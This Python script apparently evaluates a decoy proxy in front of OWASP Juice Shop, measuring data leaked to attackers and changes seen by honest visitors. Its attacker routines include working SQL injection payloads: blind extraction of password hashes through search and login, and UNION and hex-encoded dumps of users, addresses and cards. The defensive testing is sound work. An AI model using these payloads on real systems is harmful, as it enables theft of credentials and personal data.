"""
A decoy for everybody: what gets out, and what does it cost honest visitors? (semester 8)

Every request goes twice: through the proxy with `containment.own_view`, and to an untouched copy of
Juice Shop that starts from the same database. The second answer says what the application
would have shown. For an attacker that is the loot without a defence, so an attack
that does not work cannot pass for one that was stopped. For an honest visitor any difference is a cost.
The rules were fixed before the first run (docs/SEM8_PLAN.md, section 6).

    python -m tools.own_view_eval --sessions 4

Not counted as a difference: times, and ids that every copy draws at random.
"""

from __future__ import annotations

import argparse
import json
import os
import random
import re
import sqlite3
import statistics
import tempfile
import time
from collections import Counter
from concurrent.futures import ProcessPoolExecutor
from pathlib import Path

import httpx

from adf.decoy.twin import Plan, load_script
from tools import twin_eval as T
from tools.twin_stack import proxy_env, start_copy, start_proxy, two_copies, wait

DEV_SEED, FRESH_SEED = 840_000, 940_000
#: Shown by the site to anybody: who wrote a review, and what customers say.
_VARIES = re.compile(r"\d{4}-\d\d-\d\d[T ]\d\d:\d\d:\d\d(?:\.\d+)?(?:Z| \+00:00)?|\"_id\":\"\w+\"|eyJ[\w-]+\.[\w-]+\.[\w-]+")
_DRAWN = r'"(?:_id|answer)":"([^"]+)"'
_HEX = re.compile(r"\b(?:[0-9A-F]{2}){5,}\b")


class Compared(T.Visitor):
    """One visitor who asks both, and looks at both answers with an attacker's eyes."""

    def __init__(self, proxy: str, plain: str, facts: dict[str, str], public: set[str], own: set[str]) -> None:
        super().__init__(proxy, facts, own)
        self.public = public                    # to be expected on the public pages, and only there
        self.plain = httpx.Client(base_url=plain, timeout=20, trust_env=False)
        self.pairs: dict[str, str] = {}         # an id drawn here -> the one drawn there
        self.log: list[dict] = []

    def foreign(self, path: str, text: str) -> set[str]:
        for h in _HEX.findall(text):
            text += "\n" + bytes.fromhex(h).decode("utf-8", "replace")
        found = set(self.pattern.findall(text)) - self.own
        return found - self.public if path == "/api/Feedbacks" or path.endswith("/reviews") else found

    def __call__(self, method: str, path: str, **kw) -> httpx.Response:
        r = self.http.request(method, path, **kw)
        other = {k: json.loads(self._there(json.dumps(v))) for k, v in kw.items()}
        p = self.plain.request(method, self._there(path), **other)
        for mine, theirs in zip(re.findall(_DRAWN, r.text), re.findall(_DRAWN, p.text), strict=False):
            if "captcha" in path or "reviews" in path:
                self.pairs[mine] = theirs
        for name in ("token",):
            found = re.search(rf'"{name}":"(eyJ[^"]+)"', p.text)
            if found and method == "POST":
                self.plain.headers["Authorization"] = f"Bearer {found[1]}"
                self.plain.cookies.set("token", found[1])
        same = r.status_code == p.status_code and _content(r) == _content(p)
        self.log.append({"method": method, "path": re.sub(r"/\d+", "/N", path), "same": same, "status": [r.status_code, p.status_code],
                         "foreign": sorted(self.foreign(path, r.text)), "foreign_plain": sorted(self.foreign(path, p.text)),
                         "ms": r.elapsed.total_seconds() * 1000,
                         "where": None if same else _first_difference(r.text, p.text)})
        return r

    def _there(self, text: str) -> str:
        for mine, theirs in self.pairs.items():
            text = re.sub(rf'(?<![\w]){re.escape(mine)}(?![\w])', theirs, text) if len(mine) > 8 else text.replace(f'"captcha": "{mine}"', f'"captcha": "{theirs}"')
        return text

    def close(self) -> None:
        self.http.close(), self.plain.close()


def _content(r: httpx.Response):
    text = _VARIES.sub("*", r.text)
    if "captcha" in str(r.request.url):
        return sorted(r.json()) if r.status_code == 200 else text
    try:
        return json.loads(text)
    except ValueError:
        return text


def _first_difference(a: str, b: str) -> str:
    a, b = _VARIES.sub("*", a), _VARIES.sub("*", b)
    k = next((i for i, (x, y) in enumerate(zip(a, b, strict=False)) if x != y), min(len(a), len(b)))
    return f"{a[max(0, k - 40):k + 30]!r} instead of {b[max(0, k - 40):k + 30]!r}"


# -- more attackers: nothing in their answers looks private ------------------

def blind(v: Compared, rng: random.Random) -> None:
    """Reads the start of a password hash one yes/no question at a time."""
    known, user = "", rng.randint(1, 6)
    for k in range(1, 6):
        lo, hi = 0, 15
        while lo < hi:
            mid = (lo + hi) // 2
            q = (f"apple%')) AND instr('0123456789abcdef',substr((SELECT password FROM Users WHERE id={user}),{k},1))"
                 f"-1>{mid}--")
            lo, hi = (mid + 1, hi) if v("GET", T.SEARCH, params={"q": q}).json()["data"] else (lo, mid)
        known += "0123456789abcdef"[lo]
    v.learned = (user, known)


def blind_login(v: Compared, rng: random.Random) -> None:
    """The same through the login, which answers 200 or 401."""
    known, user = "", rng.randint(1, 6)
    for k in range(1, 6):
        lo, hi = 0, 15
        while lo < hi:
            mid = (lo + hi) // 2
            email = f"' OR id={user} AND instr('0123456789abcdef',substr(password,{k},1))-1>{mid}--"
            yes = v("POST", "/rest/user/login", json={"email": email, "password": "x"}).status_code == 200
            lo, hi = (mid + 1, hi) if yes else (lo, mid)
        known += "0123456789abcdef"[lo]
    v.learned = (user, known)


def encoded_dump(v: Compared, rng: random.Random) -> None:
    """Asks for everything in hexadecimal, which no list of known values recognises."""
    for table, cols in (("Users", "id,hex(email),hex(password)"), ("Addresses", "id,hex(fullName),hex(streetAddress)")):
        v("GET", T.SEARCH, params={"q": T._union(table, cols, rng)})


def baskets_only(v: Compared, rng: random.Random) -> None:
    v.login(*T.ATTACKER[:2])
    for i in rng.sample(range(1, 6), 5):
        v("GET", f"/rest/basket/{i}")


def after_newcomer(v: Compared, rng: random.Random) -> None:
    """Dumps the accounts and addresses after somebody new has joined (`newcomer`, below)."""
    for table, cols in (("Users", "id,email,password,role"), ("Addresses", "id,fullName,streetAddress,mobileNum"),
                        ("Cards", "id,fullName,cardNum,expYear"), ("SecurityAnswers", "id,answer,UserId")):
        v("GET", T.SEARCH, params={"q": T._union(table, cols, rng)})


# -- more honest visitors ----------------------------------------------------

def feedback_reader(v: Compared, rng: random.Random) -> None:
    for path in ("/api/Feedbacks", "/api/Products/1", "/rest/products/1/reviews", "/rest/languages"):
        v("GET", path)


def full_shop(v: Compared, rng: random.Random) -> None:
    v.login(*T.HONEST[:2])
    v("GET", "/rest/user/whoami")
    v("GET", f"/rest/basket/{T.HONEST[2]}")
    added = v("POST", "/api/BasketItems", json={"ProductId": rng.randint(10, 40), "BasketId": str(T.HONEST[2]), "quantity": 1})
    if added.status_code == 200:
        item = added.json()["data"]["id"]
        v("PUT", f"/api/BasketItems/{item}", json={"quantity": 2})
        v("GET", f"/rest/basket/{T.HONEST[2]}")
        v("DELETE", f"/api/BasketItems/{item}")
    for path in (f"/rest/basket/{T.HONEST[2]}", "/rest/order-history", "/api/Quantitys", "/api/Deliverys"):
        v("GET", path)


def leaves_feedback(v: Compared, rng: random.Random) -> None:
    captcha = v("GET", "/rest/captcha").json()
    v("POST", "/api/Feedbacks", json={"captchaId": captcha["captchaId"], "captcha": captcha["answer"], "rating": rng.randint(3, 5),
                                      "comment": f"Lovely shop, order {rng.randint(1000, 9999)} came on time (anonymous)"})


def newcomer(v: Compared, rng: random.Random) -> None:
    n = rng.randint(10_000, 99_999)
    v.typed = {f"noor{n}@mail.test", f"Noor Newcomer{n}", f"{n} Unseen Road", f"98{n}123", f"510510510{n}00", f"Whiskers{n}"}
    email, name, street, phone, card, pet = (next(x for x in v.typed if s in x) for s in ("@", "Newcomer", "Road", "98", "5105", "Whiskers"))
    user = v("POST", "/api/Users", json={"email": email, "password": f"pw-{n}-pw", "passwordRepeat": f"pw-{n}-pw",
                                         "securityQuestion": {"id": 1, "question": "?"}, "securityAnswer": pet}).json()["data"]["id"]
    v("POST", "/api/SecurityAnswers", json={"UserId": user, "answer": pet, "SecurityQuestionId": 1})
    v.login(email, f"pw-{n}-pw")
    v("GET", "/rest/user/whoami")
    v("POST", "/api/Addresss", json={"country": "India", "fullName": name, "mobileNum": int(phone), "zipCode": "560001",
                                     "streetAddress": street, "city": "Bengaluru", "state": "KA"})
    v("POST", "/api/Cards", json={"fullName": name, "cardNum": int(card), "expMonth": 5, "expYear": 2085})
    for path in ("/api/Addresss", "/api/Cards"):
        v("GET", path)
    v("PUT", "/rest/products/3/reviews", json={"message": f"Tasty, bought {n % 90 + 10}", "author": email})
    v("GET", "/rest/products/3/reviews")


ATTACKS = {**T.ATTACKS, **{f.__name__: f for f in (blind, blind_login, encoded_dump, baskets_only)}}
BENIGN = {**T.BENIGN, **{f.__name__: f for f in (feedback_reader, full_shop, leaves_feedback, newcomer)}}


def stored_differently(a: Path, b: Path, plan: Plan) -> dict[str, list]:
    """Tables whose rows differ between two databases, times aside: did what honest visitors wrote
    arrive in the real application as it would have without us?"""
    out = {}
    one, two = sqlite3.connect(a), sqlite3.connect(b)
    for t in plan.tables.values():
        cols = ", ".join(f'"{c}"' for c in t.columns if not re.search(r"At$|time|login", c, re.I))
        rows = [set(c.execute(f'SELECT {cols} FROM "{t.name}"').fetchall()) for c in (one, two)]
        if rows[0] != rows[1]:
            out[t.name] = [sorted(map(str, rows[0] - rows[1]))[:3], sorted(map(str, rows[1] - rows[0]))[:3]]
    one.close(), two.close()
    return out


def run(first: int, sessions: int, seed: int, port: int, own_view: bool = True) -> dict:
    rows: list[dict] = []
    start = time.time()
    plain = start_copy(f"adf-ownview-{port}-plain", port + 2)       # first, so that all three start at once
    try:
        with tempfile.TemporaryDirectory() as d, tempfile.TemporaryDirectory() as logs, \
                two_copies(Path(d), port, name=f"adf-ownview-{port}") as (copies, plan):
            folder = Path(d)
            wait(f"http://127.0.0.1:{port + 2}/rest/products/search?q=")
            (folder / "same.sql").write_text(load_script(folder / "source.sqlite", Plan.load(folder / "plan.json")), encoding="utf-8")
            plain.load(folder / "same.sql")
            facts, own = T.facts_of(folder, plan)
            conn = sqlite3.connect(folder / "source.sqlite")
            stored = dict(conn.execute("SELECT id, password FROM Users"))
            invented = dict(sqlite3.connect(folder / "twin.sqlite").execute("SELECT id, password FROM Users"))
            open_pages = httpx.Client(base_url=f"http://127.0.0.1:{port + 2}", trust_env=False)
            text = "".join(open_pages.get(p).text for p in ("/api/Feedbacks", *(f"/rest/products/{i}/reviews" for i in range(1, 50))))
            public = {f for f in facts if f in text and facts[f] not in ("Users.password", "Cards.cardNum")}
            proxy = start_proxy(proxy_env(folder, port, port + 3, ADF_LOGGING__LOG_DIR=logs, ADF_LOGGING__LABEL_DIR=logs,
                                          ADF_BAIT__ENABLED="false", ADF_CONTAINMENT__OWN_VIEW=str(own_view).lower()))
            began = time.time()
            try:
                def session(stream: str, kind: str, act, i: int, facts=facts) -> Compared:
                    v = Compared(f"http://127.0.0.1:{port + 3}", f"http://127.0.0.1:{port + 2}", facts, public,
                                 own[T.ATTACKER[2] if stream == "attack" else T.HONEST[2]])
                    v("GET", "/rest/admin/application-version")
                    act(v, random.Random(f"{seed}:{kind}:{i}"))
                    row = {"stream": stream, "kind": kind, "requests": v.log, "sid": v.http.cookies.get("adf_sid")}
                    if hasattr(v, "learned"):
                        there = f"http://127.0.0.1:{port + 2}"       # the same attack with nothing in its way
                        w = Compared(there, there, facts, public, set())
                        act(w, random.Random(f"{seed}:{kind}:{i}"))
                        w.close()
                        for name, (user, got) in (("read", v.learned), ("read_undefended", w.learned)):
                            row[name] = ("real" if stored[user].startswith(got) else
                                         "invented" if invented[user].startswith(got) else "neither")
                    rows.append(row)
                    v.close()
                    return v
                typed: dict[str, str] = {}
                differently: dict[str, list] = {}
                for stream, kinds in (("benign", BENIGN), ("attack", ATTACKS)):
                    if stream == "attack":
                        copies[0].save_database(folder / "real.after"), plain.save_database(folder / "plain.after")
                        differently = stored_differently(folder / "real.after", folder / "plain.after", plan)
                    for i in range(first, first + sessions):
                        for kind, act in kinds.items():
                            v = session(stream, kind, act, i)
                            typed |= {t: "typed later" for t in getattr(v, "typed", ())}
                for i in range(first, first + sessions):
                    session("attack", "after_newcomer", after_newcomer, i, facts={**facts, **typed})
            finally:
                proxy.terminate()
                proxy.wait(10)
            actions: dict[str, set[str]] = {}
            notes: Counter = Counter()
            for f in Path(logs).glob("proxy.*.jsonl"):
                for line in f.open(encoding="utf-8"):
                    r = json.loads(line)
                    actions.setdefault(r["session"]["session_id"], set()).add(r["decision"]["action"])
                    notes[r["run"]["notes"]] += 1
            print(f"copies up after {began - start:.0f}s, visitors took {time.time() - began:.0f}s", flush=True)
            for r in rows:
                r["diverted"] = "divert" in actions.get(r.pop("sid"), ())
            return {"rows": rows, "stored_differently": differently, "notes": dict(notes)}
    finally:
        plain.stop()


def summarise(rows: list[dict]) -> dict:
    out: dict = {"attack": {}, "benign": {}}
    for stream, kind in dict.fromkeys((r["stream"], r["kind"]) for r in rows):
        mine = [r for r in rows if (r["stream"], r["kind"]) == (stream, kind)]
        asked = [q for r in mine for q in r["requests"]]
        out[stream][kind] = {
            "sessions": len(mine), "also_caught": sum(r["diverted"] for r in mine), "foreign_values": sum(len({f for q in r["requests"] for f in q["foreign"]}) for r in mine),
            "foreign_values_undefended": sum(len({f for q in r["requests"] for f in q["foreign_plain"]}) for r in mine),
            "answers_unchanged": f"{sum(q['same'] for q in asked)}/{len(asked)}"}
        if any("read" in r for r in mine):
            out[stream][kind]["blind_reading_ended_with"] = dict(Counter(r["read"] for r in mine))
            out[stream][kind]["and_undefended_with"] = dict(Counter(r["read_undefended"] for r in mine))
    honest = [q for r in rows if r["stream"] == "benign" for q in r["requests"]]
    ms = sorted(q["ms"] for q in honest)
    out["attack_ms_median"] = round(statistics.median(q["ms"] for r in rows if r["stream"] == "attack" for q in r["requests"]), 1)
    out["honest_unchanged"] = f"{sum(q['same'] for q in honest)}/{len(honest)}"
    out["honest_ms"] = {"median": round(statistics.median(ms), 1), "p95": round(ms[int(.95 * len(ms))], 1)}
    differ: dict[str, list] = {}
    for q in honest:
        if not q["same"]:
            differ.setdefault(f"{q['method']} {q['path']} {q['status'][0]}/{q['status'][1]}", [0, q["where"]])[0] += 1
    out["honest_differences"] = differ
    return out


def main() -> None:
    ap = argparse.ArgumentParser(description="Own view on Juice Shop: leaks and honest cost.")
    ap.add_argument("--sessions", type=int, default=4, help="per kind of visitor")
    ap.add_argument("--seed", type=int, default=DEV_SEED)
    ap.add_argument("--fresh-seeds", action="store_true", help="kept aside for a reported run; use them once")
    ap.add_argument("--port", type=int, default=24000, help="and the nine after it, for every shard")
    ap.add_argument("--shards", type=int, default=1, help="this many separate sets of copies at once; 1 for the times")
    ap.add_argument("--without", action="store_true", help="the same proxy with own view off, for the times")
    ap.add_argument("--out", default="data/eval/own_view_dev.json")
    args = ap.parse_args()
    if args.fresh_seeds:
        args.seed = FRESH_SEED
        if os.path.exists(args.out):
            raise SystemExit(f"{args.out} exists: the reported run is made once.")
    started = time.time()
    if args.sessions % args.shards:
        raise SystemExit("--sessions must be a multiple of --shards")
    each = args.sessions // args.shards
    with ProcessPoolExecutor(args.shards) as pool:      # processes: the pause between two logins is per process
        jobs = [pool.submit(run, k * each, each, args.seed, args.port + 10 * k, not args.without) for k in range(args.shards)]
        parts = [j.result() for j in jobs]
    done = {"rows": [r for p in parts for r in p["rows"]], "notes": dict(sum((Counter(p["notes"]) for p in parts), Counter())),
            "stored_differently": [p["stored_differently"] for p in parts if p["stored_differently"]]}
    result = {"seed": args.seed, "sessions_per_kind": args.sessions, "own_view": not args.without,
              "summary": summarise(done["rows"]),
              "stored_differently_after_honest_visitors": done["stored_differently"], "notes": done["notes"], "rows": done["rows"]}
    for q in (q for r in result["rows"] for q in r["requests"]):
        q["foreign_plain"], q["ms"] = len(q["foreign_plain"]), round(q["ms"], 1)       # a count is enough, and short
    Path(args.out).write_text(json.dumps(result, separators=(",", ":")) + "\n", encoding="utf-8")
    print(json.dumps({k: v for k, v in result.items() if k != "rows"}, indent=1, ensure_ascii=False))
    print(f"wrote {args.out} ({time.time() - started:.0f}s)")


if __name__ == "__main__":
    main()
